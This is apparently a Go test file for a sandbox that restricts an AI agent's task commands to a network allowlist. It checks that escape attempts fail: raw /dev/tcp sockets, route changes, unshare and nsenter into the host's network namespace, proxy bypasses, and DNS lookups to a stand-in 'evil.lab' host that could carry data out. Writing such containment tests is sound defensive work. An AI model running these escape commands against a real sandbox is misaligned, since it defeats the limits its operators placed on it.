package sandbox

import (
	"context"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/http/httputil"
	"net/netip"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strconv"
	"strings"
	"sync"
	"testing"
	"time"

	actool "github.com/Autumn-27/norma/tool"
	"golang.org/x/net/dns/dnsmessage"
)

// machineIP is an address of this machine that is not the loopback: the "target" of the tests.
func machineIP(t *testing.T) netip.Addr {
	t.Helper()
	addrs, _ := net.InterfaceAddrs()
	for _, a := range addrs {
		if p, err := netip.ParsePrefix(a.String()); err == nil && p.Addr().Is4() && !p.Addr().IsLoopback() && !p.Addr().IsLinkLocalUnicast() {
			return p.Addr()
		}
	}
	t.Skip("this machine has no network")
	return netip.Addr{}
}

type netLab struct {
	data, dir string
	ip        netip.Addr
	mu        sync.Mutex
	limits    map[string]*Network
	fail      error
	asked     []string // names that reached the name server of the machine
}

func (l *netLab) set(owner string, n *Network) {
	l.mu.Lock()
	defer l.mu.Unlock()
	if n != nil {
		if n.Name == nil {
			n.Name = func(string) bool { return false }
		}
		if n.Address == nil {
			n.Address = func(ip netip.Addr) bool { return !ip.IsLinkLocalUnicast() && !ip.IsLoopback() }
		}
	}
	l.limits[owner] = n
}

func (l *netLab) names() []string { l.mu.Lock(); defer l.mu.Unlock(); return slices.Clone(l.asked) }

func newNetLab(t *testing.T) *netLab {
	t.Helper()
	if p := NetworkProblem(); p != "" {
		t.Skip(p)
	}
	l := &netLab{ip: machineIP(t), limits: map[string]*Network{}}
	data, task := lab(t)
	l.data, l.dir = data, filepath.Join(task, "i1")
	l.nameServer(t)
	if err := SetNetwork(func(owner string) (*Network, error) {
		l.mu.Lock()
		defer l.mu.Unlock()
		return l.limits[owner], l.fail
	}); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		for owner := range l.limits {
			nets.remove(owner)
		}
		nets = nil
	})
	return l
}

// nameServer answers every name with the address of the machine, except metadata.* and local.*.
func (l *netLab) nameServer(t *testing.T) {
	pc, err := net.ListenPacket("udp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	conf := filepath.Join(t.TempDir(), "resolv.conf")
	if err := os.WriteFile(conf, []byte("nameserver "+pc.LocalAddr().String()+"\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	old := resolvConf
	resolvConf = conf
	t.Cleanup(func() { pc.Close(); resolvConf = old })
	go func() {
		buf := make([]byte, 2048)
		for {
			n, from, err := pc.ReadFrom(buf)
			if err != nil {
				return
			}
			var m dnsmessage.Message
			if m.Unpack(buf[:n]) != nil {
				continue
			}
			q := m.Questions[0]
			l.mu.Lock()
			l.asked = append(l.asked, q.Name.String())
			l.mu.Unlock()
			m.Response, m.Additionals = true, nil
			ip := l.ip
			switch {
			case strings.HasPrefix(q.Name.String(), "metadata."):
				ip = netip.MustParseAddr("169.254.169.254")
			case strings.HasPrefix(q.Name.String(), "local."):
				ip = netip.MustParseAddr("127.0.0.1")
			}
			if q.Type == dnsmessage.TypeA {
				m.Answers = []dnsmessage.Resource{{Header: dnsmessage.ResourceHeader{Name: q.Name, Class: q.Class, TTL: 60}, Body: &dnsmessage.AResource{A: ip.As4()}}}
			}
			raw, _ := m.Pack()
			_, _ = pc.WriteTo(raw, from)
		}
	}()
}

// web starts a target on addr and returns its port.
func web(t *testing.T, addr, body string) string {
	t.Helper()
	l, err := net.Listen("tcp", net.JoinHostPort(addr, "0"))
	if err != nil {
		t.Fatal(err)
	}
	s := &http.Server{Handler: http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) { fmt.Fprint(w, body) })}
	go func() { _ = s.Serve(l) }()
	t.Cleanup(func() { s.Close() })
	_, port, _ := net.SplitHostPort(l.Addr().String())
	return port
}

func only(ip netip.Addr) []netip.Prefix { return []netip.Prefix{netip.PrefixFrom(ip, ip.BitLen())} }

func TestNetworkOnlyReachesTheAllowlist(t *testing.T) {
	l := newNetLab(t)
	port := web(t, l.ip.String(), "target-page")
	local := web(t, "127.0.0.1", "server-page")
	host := l.ip.String() + ":" + port

	// Another address of the allowlist: this machine is not a target.
	l.set("tasks/7", &Network{Allow: []netip.Prefix{netip.MustParsePrefix("198.51.100.0/24")}, Name: func(n string) bool { return n == "app.lab" || n == "metadata.lab" }})
	for name, command := range map[string]string{
		"address":              "curl -sS -m5 http://" + host,
		"built at run time":    `a=$(echo ` + l.ip.String() + ` | rev); curl -sS -m5 "http://$(echo $a | rev):` + port + `"`,
		"python":               `python3 -c "import urllib.request as u; print(u.urlopen('http://` + host + `', timeout=5).read())"`,
		"bash without program": `exec 3<>/dev/tcp/` + l.ip.String() + `/` + port + ` && printf 'GET / HTTP/1.0\r\n\r\n' >&3 && cat <&3`,
		"this machine":         "curl -sS -m5 http://127.0.0.1:" + local,
		"gateway":              "curl -sS -m5 http://192.0.2.1:" + local,
		"own address":          "curl -sS -m5 http://192.0.2.2:" + local,
		"name outside":         "curl -sS -m5 http://evil.lab:" + port,
		"new route":            "ip route add " + l.ip.String() + "/32 via 192.0.2.1 dev net0; curl -sS -m5 http://" + host,
		"new route, own ns":    "unshare -Ur ip route replace default via 192.0.2.1 dev net0; curl -sS -m5 http://" + host,
		"network of pid 1":     "nsenter -t 1 -n curl -sS -m5 http://" + host,
	} {
		if out := bash(t, l.dir, command); strings.Contains(out, "-page") {
			t.Errorf("%s: got out of the allowlist:\n%s", name, out)
		}
	}
	// A refused name does not leave the machine: it could carry data.
	bash(t, l.dir, "getent hosts secret-data.evil.lab; python3 -c \"import socket; socket.gethostbyname('more.evil.lab')\"")
	for _, name := range l.names() {
		if strings.Contains(name, "evil") {
			t.Errorf("the name server of the machine was asked for %s", name)
		}
	}

	if out := bash(t, l.dir, "ip -4 route; ip -6 route"); strings.Contains(out, "default via") || !strings.Contains(out, "unreachable default") {
		t.Errorf("there is a way out for any address: %s", out)
	}

	// An allowed name opens the way to its address, and only then.
	if out := bash(t, l.dir, "curl -sS -m5 http://app.lab:"+port); !strings.Contains(out, "target-page") {
		t.Errorf("the allowed name did not work: %s", out)
	}
	if out := bash(t, l.dir, "getent ahostsv4 metadata.lab || echo no-address"); !strings.Contains(out, "no-address") {
		t.Errorf("an allowed name led to the metadata service: %s", out)
	}
	// Scanners take the same way as the Bash of the agent.
	raw, err := Command(t.Context(), l.dir, nil, "curl", "-sS", "-m5", "http://127.0.0.1:"+local).CombinedOutput()
	if err == nil || strings.Contains(string(raw), "-page") {
		t.Errorf("a program started by the server got out: %s", raw)
	}
	name, args := MCP("probe", "tasks/7", nil, "curl", []string{"-sS", "-m5", "http://127.0.0.1:" + local})
	raw, err = commandOutput(name, args...)
	if err == nil || strings.Contains(string(raw), "-page") {
		t.Errorf("an MCP server of the task got out: %s", raw)
	}

	// Other tasks are not affected.
	other := filepath.Join(l.data, "tasks", "9")
	if err := os.MkdirAll(other, 0o755); err != nil {
		t.Fatal(err)
	}
	if out := bash(t, other, "curl -sS -m5 http://"+host+" http://127.0.0.1:"+local); !strings.Contains(out, "target-page") || !strings.Contains(out, "server-page") {
		t.Errorf("a task without allowlist lost the network: %s", out)
	}

	// A new rule is worth for the next command, and removing it too.
	l.set("tasks/7", &Network{Allow: only(l.ip)})
	if out := bash(t, l.dir, "curl -sS -m5 http://"+host); !strings.Contains(out, "target-page") {
		t.Errorf("the address was allowed and does not answer: %s", out)
	}
	wide := netip.PrefixFrom(l.ip, 8).Masked()
	l.set("tasks/7", &Network{Allow: []netip.Prefix{wide}, Deny: only(l.ip)})
	if out := bash(t, l.dir, "curl -sS -m5 http://"+host); strings.Contains(out, "-page") {
		t.Errorf("a blocked address inside an allowed range answered: %s", out)
	}
	l.set("tasks/7", &Network{Allow: []netip.Prefix{netip.MustParsePrefix("0.0.0.0/0"), netip.MustParsePrefix("::/0")}})
	if out := bash(t, l.dir, "curl -sS -m5 http://"+host); !strings.Contains(out, "target-page") {
		t.Errorf("with everything allowed the target does not answer: %s", out)
	}
}

func commandOutput(name string, args ...string) ([]byte, error) {
	ctx, cancel := context.WithTimeout(context.Background(), 20*time.Second)
	defer cancel()
	cmd := exec.CommandContext(ctx, name, args...)
	return cmd.CombinedOutput()
}

func TestNetworkFailsClosed(t *testing.T) {
	l := newNetLab(t)
	port := web(t, "127.0.0.1", "server-page")
	command := "curl -sS -m5 http://127.0.0.1:" + port
	setFail := func(err error) { l.mu.Lock(); l.fail = err; l.mu.Unlock() }
	setFail(fmt.Errorf("the database is away"))
	if out := bash(t, l.dir, command); !strings.Contains(out, "database is away") || strings.Contains(out, "-page") {
		t.Errorf("without the rules the command must be refused: %s", out)
	}
	setFail(nil)
	l.set("tasks/7", &Network{})
	t.Run("without pasta", func(t *testing.T) {
		path := os.Getenv("PATH")
		t.Setenv("PATH", filepath.Join(l.data, "bin"))
		_, err := nets.enter("tasks/7")
		t.Setenv("PATH", path)
		if err == nil || !strings.Contains(err.Error(), "not installed") {
			t.Errorf("got %v", err)
		}
	})
	// The process inside dies: commands lose the network instead of using the one of the machine.
	if out := bash(t, l.dir, "echo ok"); !strings.Contains(out, "ok") {
		t.Fatal(out)
	}
	a := nets.areas["tasks/7"]
	p, _ := os.FindProcess(a.pid)
	_ = p.Kill()
	<-a.done
	if out := bash(t, l.dir, "echo ok; "+command); !strings.Contains(out, "ok") || strings.Contains(out, "-page") {
		t.Errorf("after losing its network: %s", out)
	}
}

func TestNetworkLoopbackTargets(t *testing.T) {
	l := newNetLab(t)
	target, other := web(t, "127.0.0.1", "target-page"), web(t, "127.0.0.1", "server-page")
	l.set("tasks/7", &Network{Loopback: target})
	if out := bash(t, l.dir, "sleep 0.3; curl -sS -m5 http://localhost:"+target); !strings.Contains(out, "target-page") {
		t.Errorf("the local target does not answer: %s", out)
	}
	if out := bash(t, l.dir, "curl -sS -m5 http://127.0.0.1:"+other); strings.Contains(out, "-page") {
		t.Errorf("another port of this machine answered: %s", out)
	}
	private, _ := strconv.Atoi(other)
	olderPasta.Store(false) // as in a server that has just started
	l.set("tasks/7", &Network{Loopback: "auto", Private: []int{private, private}})
	if out := bash(t, l.dir, "for i in 1 2 3 4 5 6; do curl -sS -m5 http://127.0.0.1:"+target+" && break; sleep 0.5; done"); !strings.Contains(out, "target-page") {
		t.Errorf("with every port allowed, the target does not answer: %s", out)
	}
	if out := bash(t, l.dir, "curl -sS -m5 http://127.0.0.1:"+other); strings.Contains(out, "-page") {
		t.Errorf("the port of the server answered: %s", out)
	}
	l.set("tasks/7", &Network{Loopback: "auto", Name: func(n string) bool { return n == "local.lab" }, Address: func(netip.Addr) bool { return true }})
	if out := bash(t, l.dir, "for i in 1 2 3 4 5 6; do curl -sS -m5 http://local.lab:"+target+" && break; sleep 0.5; done"); !strings.Contains(out, "target-page") {
		t.Errorf("a name of this machine does not answer: %s", out)
	}
}

// Commands of one task share the network: one opens a port and another uses it. A listener is also
// reachable from outside, where the target calls back.
func TestNetworkIsSharedByTheTask(t *testing.T) {
	l := newNetLab(t)
	l.set("tasks/7", &Network{Allow: only(l.ip)})
	l.set("tasks/8", &Network{Allow: only(l.ip)})
	free, _ := net.Listen("tcp", "127.0.0.1:0")
	_, port, _ := net.SplitHostPort(free.Addr().String())
	free.Close()
	cmd := Command(t.Context(), l.dir, nil, "python3", "-m", "http.server", port)
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	defer func() { _ = cmd.Cancel(); _ = cmd.Wait() }()
	try := "for i in 1 2 3 4 5 6 7 8; do curl -sS -m5 http://127.0.0.1:" + port + " && break; sleep 0.4; done"
	if out := bash(t, l.dir, try); !strings.Contains(out, "Directory listing") {
		t.Errorf("the port opened by another command of the task does not answer: %s", out)
	}
	if out := bash(t, filepath.Join(l.data, "tasks", "8"), "curl -sS -m5 http://127.0.0.1:"+port); strings.Contains(out, "Directory listing") {
		t.Errorf("another task reached it: %s", out)
	}
	var err error
	for range 20 {
		var res *http.Response
		if res, err = http.Get("http://" + net.JoinHostPort(l.ip.String(), port)); err == nil {
			res.Body.Close()
			break
		}
		time.Sleep(200 * time.Millisecond)
	}
	if err != nil {
		t.Errorf("the target cannot call back: %v", err)
	}
}

func TestNetworkProxyIsNotAWayAround(t *testing.T) {
	l := newNetLab(t)
	port := web(t, l.ip.String(), "target-page")
	local := web(t, "127.0.0.1", "server-page")
	var mu sync.Mutex
	var seen []string
	// A plain proxy, as the recording one, that goes anywhere.
	direct := &http.Transport{DialContext: func(ctx context.Context, network, addr string) (net.Conn, error) {
		if strings.HasPrefix(addr, "app.lab:") {
			addr = l.ip.String() + strings.TrimPrefix(addr, "app.lab")
		}
		return (&net.Dialer{}).DialContext(ctx, network, addr)
	}}
	forward := &httputil.ReverseProxy{Rewrite: func(*httputil.ProxyRequest) {}, Transport: direct}
	up := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		seen = append(seen, r.Method+" "+r.Host)
		mu.Unlock()
		if r.Method != http.MethodConnect {
			forward.ServeHTTP(w, r)
			return
		}
		out, err := direct.DialContext(r.Context(), "tcp", r.Host)
		if err != nil {
			w.WriteHeader(http.StatusBadGateway)
			return
		}
		c, _, _ := http.NewResponseController(w).Hijack()
		_, _ = io.WriteString(c, "HTTP/1.1 200 OK\r\n\r\n")
		go func() { _, _ = io.Copy(out, c); out.Close() }()
		_, _ = io.Copy(c, out)
		c.Close()
	}))
	defer up.Close()
	u, _ := url.Parse(up.URL)
	// The operator's proxy, at an address the commands could not reach by themselves.
	remote := "http://user:pass@" + net.JoinHostPort("localhost", u.Port())
	limits := func(proxy string) *Network {
		return &Network{Allow: []netip.Prefix{netip.MustParsePrefix("198.51.100.0/24")}, Proxies: []string{proxy},
			Name: func(n string) bool { return n == "app.lab" }}
	}
	for name, proxy := range map[string]string{"recording": up.URL, "operator": remote} {
		l.set("tasks/7", limits(proxy))
		env := []string{"HTTP_PROXY=" + proxy, "http_proxy=" + proxy, "HTTPS_PROXY=" + proxy}
		run := func(command string) string {
			out, _ := call(t, actool.NewBash(), &actool.ToolContext{WorkingDir: l.dir, Env: env}, map[string]any{"command": command})
			return out
		}
		if out := run("curl -sS -m5 http://app.lab:" + port); !strings.Contains(out, "target-page") {
			t.Errorf("%s: the target does not answer through the proxy: %s", name, out)
		}
		if out := run("curl -sS -m5 -p http://app.lab:" + port); !strings.Contains(out, "target-page") {
			t.Errorf("%s: the tunnel does not work: %s", name, out)
		}
		mu.Lock()
		seen = nil
		mu.Unlock()
		for _, command := range []string{
			"curl -sS -m5 http://127.0.0.1:" + local, "curl -sS -m5 --noproxy '' http://127.0.0.1:" + local,
			"curl -sS -m5 http://evil.lab:" + port, "curl -sS -m5 -p http://" + l.ip.String() + ":" + port,
			"curl -sS -m5 -H 'Host: evil.lab' http://evil.lab:" + port,
		} {
			if out := run(command); strings.Contains(out, "-page") {
				t.Errorf("%s: %s went around the allowlist: %s", name, command, out)
			}
		}
		mu.Lock()
		if len(seen) > 0 {
			t.Errorf("%s: the proxy received %v", name, seen)
		}
		mu.Unlock()
	}
}

func TestNetworkCancelAndEnd(t *testing.T) {
	l := newNetLab(t)
	l.set("tasks/7", &Network{Allow: only(l.ip)})
	ctx, cancel := context.WithCancel(t.Context())
	marker := "echis-cancel-" + strconv.Itoa(os.Getpid())
	cmd := Command(ctx, l.dir, nil, "bash", "-c", "(exec -a "+marker+" sleep 60) & (exec -a "+marker+" sleep 60)")
	if err := cmd.Start(); err != nil {
		t.Fatal(err)
	}
	running := func() (n int) {
		dirs, _ := filepath.Glob("/proc/[0-9]*/cmdline")
		for _, f := range dirs {
			if raw, _ := os.ReadFile(f); strings.HasPrefix(string(raw), marker) {
				n++
			}
		}
		return n
	}
	for i := 0; running() < 2 && i < 50; i++ {
		time.Sleep(100 * time.Millisecond)
	}
	a := nets.areas["tasks/7"]
	if running() != 2 || !a.busy() {
		t.Fatalf("the command is not running (%d, %v)", running(), a.busy())
	}
	cancel()
	_ = cmd.Wait()
	for i := 0; running() > 0 && i < 30; i++ {
		time.Sleep(100 * time.Millisecond)
	}
	if n := running(); n != 0 {
		t.Errorf("%d processes survived the cancel", n)
	}
	if a.busy() {
		t.Error("the network still looks busy")
	}
	// Deleting the task ends its network.
	done := a.done
	if err := RemoveOwned(l.data, "tasks/7"); err != nil {
		t.Fatal(err)
	}
	select {
	case <-done:
	case <-time.After(5 * time.Second):
		t.Error("the network of a deleted task is still there")
	}
}
